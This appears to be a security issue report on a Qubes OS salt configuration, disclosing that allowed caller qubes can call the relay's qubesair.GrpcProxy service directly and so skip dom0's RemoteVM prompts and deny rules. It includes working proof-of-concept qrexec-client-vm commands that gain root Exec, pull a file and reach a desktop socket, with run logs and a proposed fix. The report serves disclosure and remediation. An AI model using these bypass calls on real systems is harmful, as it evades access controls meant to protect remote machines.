Title: Allowed callers can skip the RemoteVM policy by calling the relay directly [sec:mid]

A qube that is allowed to use RemoteVMs can also call the relay's transport service itself and name any RemoteVM and any service in the argument. dom0 allows that call without a prompt, so none of the rules for calls to a RemoteVM apply to it.

Security grounds: a compromised local qube listed in `remotevm.grpc.csr.allowed_callers` controls the target and service of its own qrexec calls. A direct call to `qubesair.GrpcProxy` on the relay gets it around dom0's rules for RemoteVMs: the prompt for Exec, FileCopy and StartApp, the desktop grants, and the deny for every other service. The policy states the intent: "Exec runs a command on the remote, so it defaults to `ask` (dom0 confirms each call)" ([`grpc-policy.sls:121-122`](https://github.com/slchris/qubes-salt-config/blob/08470ce01229f97eb4d4c247250c96f5aad9cf15/salt/mgmt/remotevm/grpc-policy.sls#L121-L122)). This matters once a qube other than the console is a caller and an agent allows Exec or FileCopy or runs the desktop. The defaults have neither, but the desktop guide's example adds a work qube to the callers ([`docs/qubesair-desktop.md:30-33`](https://github.com/slchris/qubes-salt-config/blob/08470ce01229f97eb4d4c247250c96f5aad9cf15/docs/qubesair-desktop.md#L30-L33)). Shown: on Qubes OS 4.3.2 with the `relay-call` and `qubes-air-agent` of release v0.2.3, four direct calls returned exit 0 with no prompt: Exec, a FileCopy pull, Exec on a second RemoteVM that the test policy did not cover, and the agent's desktop socket with no desktop grant. A test listener stood in for Xpra.

Setup: qubes-salt-config `08470ce`, `qubes-core-qrexec` 4.3.15, a caller `work`, a relay qube `relay`, a RemoteVM `remote-dev1`, and `exec_action` at its default `ask`. The run made this call in `work`:

```
printf "[\"/usr/bin/id\"]\n" | qrexec-client-vm relay qubesair.GrpcProxy+remote-dev1+qubesair.Exec
```

Expected: `Request refused`, because the same Exec addressed to `remote-dev1` asks first. The run printed:

```
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.Exec
relay-call: target=dev1 service="qubesair.Exec" endpoint=127.0.0.1:8443 stream=false
uid=0(root) gid=0(root) groups=0(root) context=system_u:system_r:unconfined_service_t:s0
EXIT=0
```

With the per-caller `qubesair.GrpcProxy` allow removed from the test policy, the same call printed `Request refused` (exit 126), and `qubesair.Ping` addressed to `remote-dev1` still reached the agent.

Cause: section B of the policy ([`grpc-policy.sls:157-162`](https://github.com/slchris/qubes-salt-config/blob/08470ce01229f97eb4d4c247250c96f5aad9cf15/salt/mgmt/remotevm/grpc-policy.sls#L157-L162)) assumes that dom0 checks the rewritten transport call against the policy a second time. qrexec 4.3 asks the policy once, for the call to the RemoteVM, and runs the rewritten service on the relay ([`daemon/qrexec-daemon.c:1203-1219`](https://github.com/QubesOS/qubes-core-qrexec/blob/205db68abd6d89dff1bc03bce8ce0c88749b7248/daemon/qrexec-daemon.c#L1203-L1219), [`qrexec/policy/parser.py:836-857`](https://github.com/QubesOS/qubes-core-qrexec/blob/205db68abd6d89dff1bc03bce8ce0c88749b7248/qrexec/policy/parser.py#L836-L857)). So lines 160-162 match only a qube that names the relay itself. This repository's SSH policy state already says "no relay name appears in these rules" ([`policy.sls:8-10`](https://github.com/slchris/qubes-salt-config/blob/08470ce01229f97eb4d4c247250c96f5aad9cf15/salt/mgmt/remotevm/policy.sls#L8-L10)).

Fix: delete the per-caller loop on lines 160-162 and the comments about a second lookup (lines 11-12 and 157-159). Keep the deny on line 165. Line 164 (`@adminvm`) is unused too and harmless. qrexec 4.3.15's parser, run on the policy this state renders, refuses the direct call without those lines and resolves calls through a RemoteVM as before. The repository's 141 tests pass both ways. The live run used a hand-written copy of the rules, with both agents inside the relay qube. We can open a PR with the deletion and a test.

The SSH policy in qubes-air has the same rule, reported there: SIBLING_URL

Calls, policies and all three runs: PROOF_URL

<details>
<summary>Qubes OS 4.3.2, v0.2.3 binaries: four direct calls succeed with the allow lines, are refused without them, and succeed again when the lines are back</summary>

The calls, in `work`:

```text
work$ qrexec-client-vm remote-dev1 qubesair.Ping </dev/null
work$ printf "[\"/usr/bin/id\"]\n" | qrexec-client-vm relay qubesair.GrpcProxy+remote-dev1+qubesair.Exec
work$ printf "pull /tmp/data-dev1/flag.txt\n" | qrexec-client-vm relay qubesair.GrpcProxy+remote-dev1+qubesair.FileCopy
work$ printf "[\"/usr/bin/id\"]\n" | qrexec-client-vm relay qubesair.GrpcProxy+remote-dev2+qubesair.Exec
work$ printf "HELLO_XPRA_BYPASS\n" | qrexec-client-vm relay qubesair.GrpcProxy+remote-dev1+qubesair.StreamDesktop
```

Their output in the three runs (excerpt, the complete log is on the linked page):

```text
================ RUN 1: STOCK POLICY ================
--- Legit RemoteVM Ping via real GrpcProxy -> real v0.2.3 relay-call -> real v0.2.3 agent ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.Ping
relay-call: target=dev1 service="qubesair.Ping" endpoint=127.0.0.1:8443 stream=false
pong dev1 1797252662
EXIT=0
--- DIRECT GrpcProxy -> real agent Exec (skips ask) ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.Exec
relay-call: target=dev1 service="qubesair.Exec" endpoint=127.0.0.1:8443 stream=false
uid=0(root) gid=0(root) groups=0(root) context=system_u:system_r:unconfined_service_t:s0
EXIT=0
--- DIRECT GrpcProxy -> real agent FileCopy pull (skips ask & service_grants) ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.FileCopy
relay-call: target=dev1 service="qubesair.FileCopy" endpoint=127.0.0.1:8443 stream=false
SECRET_FROM_DEV1_REMOTE_AGENT
EXIT=0
--- DIRECT GrpcProxy -> untagged remote-dev2 real agent Exec (skips @tag:remote-zone) ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev2 service=qubesair.Exec
relay-call: target=dev2 service="qubesair.Exec" endpoint=127.0.0.1:8444 stream=false
uid=0(root) gid=0(root) groups=0(root) context=system_u:system_r:unconfined_service_t:s0
EXIT=0
--- DIRECT GrpcProxy -> real agent StreamDesktop (skips ConnectDesktop deny / empty desktop_grants) ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.StreamDesktop
relay-call: target=dev1 service="qubesair.StreamDesktop" endpoint=127.0.0.1:8443 stream=false
XPRA_DESKTOP_SOCKET_REACHED_UID1000
EXIT=0

================ RUN 2: POLICY WITHOUT THE DIRECT ALLOW LINES ================
--- Legit RemoteVM Ping via real GrpcProxy -> real v0.2.3 relay-call -> real v0.2.3 agent ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.Ping
relay-call: target=dev1 service="qubesair.Ping" endpoint=127.0.0.1:8443 stream=false
pong dev1 1797252667
EXIT=0
--- DIRECT GrpcProxy -> real agent Exec (skips ask) ---
Request refused
EXIT=126
--- DIRECT GrpcProxy -> real agent FileCopy pull (skips ask & service_grants) ---
Request refused
EXIT=126
--- DIRECT GrpcProxy -> untagged remote-dev2 real agent Exec (skips @tag:remote-zone) ---
Request refused
EXIT=126
--- DIRECT GrpcProxy -> real agent StreamDesktop (skips ConnectDesktop deny / empty desktop_grants) ---
Request refused
EXIT=126

================ RUN 3: STOCK POLICY AGAIN ================
--- Legit RemoteVM Ping via real GrpcProxy -> real v0.2.3 relay-call -> real v0.2.3 agent ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.Ping
relay-call: target=dev1 service="qubesair.Ping" endpoint=127.0.0.1:8443 stream=false
pong dev1 1797252670
EXIT=0
--- DIRECT GrpcProxy -> real agent Exec (skips ask) ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.Exec
relay-call: target=dev1 service="qubesair.Exec" endpoint=127.0.0.1:8443 stream=false
uid=0(root) gid=0(root) groups=0(root) context=system_u:system_r:unconfined_service_t:s0
EXIT=0
--- DIRECT GrpcProxy -> real agent FileCopy pull (skips ask & service_grants) ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.FileCopy
relay-call: target=dev1 service="qubesair.FileCopy" endpoint=127.0.0.1:8443 stream=false
SECRET_FROM_DEV1_REMOTE_AGENT
EXIT=0
--- DIRECT GrpcProxy -> untagged remote-dev2 real agent Exec (skips @tag:remote-zone) ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev2 service=qubesair.Exec
relay-call: target=dev2 service="qubesair.Exec" endpoint=127.0.0.1:8444 stream=false
uid=0(root) gid=0(root) groups=0(root) context=system_u:system_r:unconfined_service_t:s0
EXIT=0
--- DIRECT GrpcProxy -> real agent StreamDesktop (skips ConnectDesktop deny / empty desktop_grants) ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.StreamDesktop
relay-call: target=dev1 service="qubesair.StreamDesktop" endpoint=127.0.0.1:8443 stream=false
XPRA_DESKTOP_SOCKET_REACHED_UID1000
EXIT=0
```

</details>

Models used: finding by Gemini 4 Neon, verification by Gemini 4 Neon and Claude Fable 5.2, review by Claude Opus 5.5, GPT 6.3 Astra and Gemini 4 Neon, text by Claude Fable 5.2.
Written with AI assistance.
